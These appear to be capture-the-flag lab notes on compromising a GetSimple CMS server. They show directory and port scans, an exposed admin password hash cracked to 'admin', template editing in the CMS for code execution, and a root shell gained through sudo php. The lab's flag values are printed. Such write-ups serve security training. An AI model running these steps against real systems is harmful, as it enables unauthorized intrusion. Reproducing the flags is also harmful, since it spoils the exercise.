ip given ```10.129.248.170```

```bash
└─$ gobuster dir -u http://10.129.248.170 -w /usr/share/seclists/Discovery/Web-Content/common.txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.129.248.170
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/.hta                 (Status: 403) [Size: 279]
/.htaccess            (Status: 403) [Size: 279]
/.htpasswd            (Status: 403) [Size: 279]
/admin                (Status: 301) [Size: 316] [--> http://10.129.248.170/admin/]
/backups              (Status: 301) [Size: 318] [--> http://10.129.248.170/backups/]
/data                 (Status: 301) [Size: 315] [--> http://10.129.248.170/data/]
/index.php            (Status: 200) [Size: 5485]
/plugins              (Status: 301) [Size: 318] [--> http://10.129.248.170/plugins/]
/robots.txt           (Status: 200) [Size: 32]
/server-status        (Status: 403) [Size: 279]
/sitemap.xml          (Status: 200) [Size: 431]
/theme                (Status: 301) [Size: 316] [--> http://10.129.248.170/theme/]
Progress: 4746 / 4747 (99.98%)
===============================================================
Finished
===============================================================
```

```bash
└─$ nmap -sV -sC 10.129.248.170                                       
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-27 15:20 EAT
Nmap scan report for 10.129.248.170
Host is up (0.15s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 4c:73:a0:25:f5:fe:81:7b:82:2b:36:49:a5:4d:c8:5e (RSA)
|   256 e1:c0:56:d0:52:04:2f:3c:ac:9a:e7:b1:79:2b:bb:13 (ECDSA)
|_  256 52:31:47:14:0d:c3:8e:15:73:e3:c4:24:a2:3a:12:77 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
| http-robots.txt: 1 disallowed entry 
|_/admin/
|_http-title: Welcome to GetSimple! - gettingstarted
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 17.89 seconds

```

## /data/users/admin.xml

```xml
<item>
	<USR>admin</USR>
	<NAME/>
	<PWD>d033e22ae348aeb5660fc2140aec35850c4da997</PWD> 
	<EMAIL>admin@gettingstarted.com</EMAIL>
	<HTMLEDITOR>1</HTMLEDITOR>
	<TIMEZONE/>
	<LANG>en_US</LANG>
</item>
```

de-crypted ```d033e22ae348aeb5660fc2140aec35850c4da997``` to "admin" 

## admin/theme-edit.php

- theme/Innovation/**template.php**
found a way to edit the template.php script 

![[Pasted image 20250727155744.png]]

## sudo -l
```shell
www-data@gettingstarted:....$ sudo -l
sudo -l
Matching Defaults entries for www-data on gettingstarted:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on gettingstarted:
    (ALL : ALL) NOPASSWD: /usr/bin/php

```


```shell
www-data@gettingstarted:/var/www/html/theme/Innovation$ cd /home/mrb3n
cd /home/mrb3n
www-data@gettingstarted:/home/mrb3n$ ls -l 
ls -l 
total 4
-rw-rw-r-- 1 mrb3n mrb3n 33 Feb 16  2021 user.txt
www-data@gettingstarted:/home/mrb3n$ cat user.txt
cat user.txt
7002d65b149b0a4d19132a66feed21d8
```


```shell
www-data@gettingstarted:/home/mrb3n$ sudo /usr/bin/php -r 'system("/bin/sh");'
<me/mrb3n$ sudo /usr/bin/php -r 'system("/bin/sh");'
ls
ls
user.txt
whoami
whoami
root
cd /root
cd /root
ls
ls
root.txt
snap
cat root.txt
cat root.txt
f1fba6e9f71efb2630e6e34da6387842

```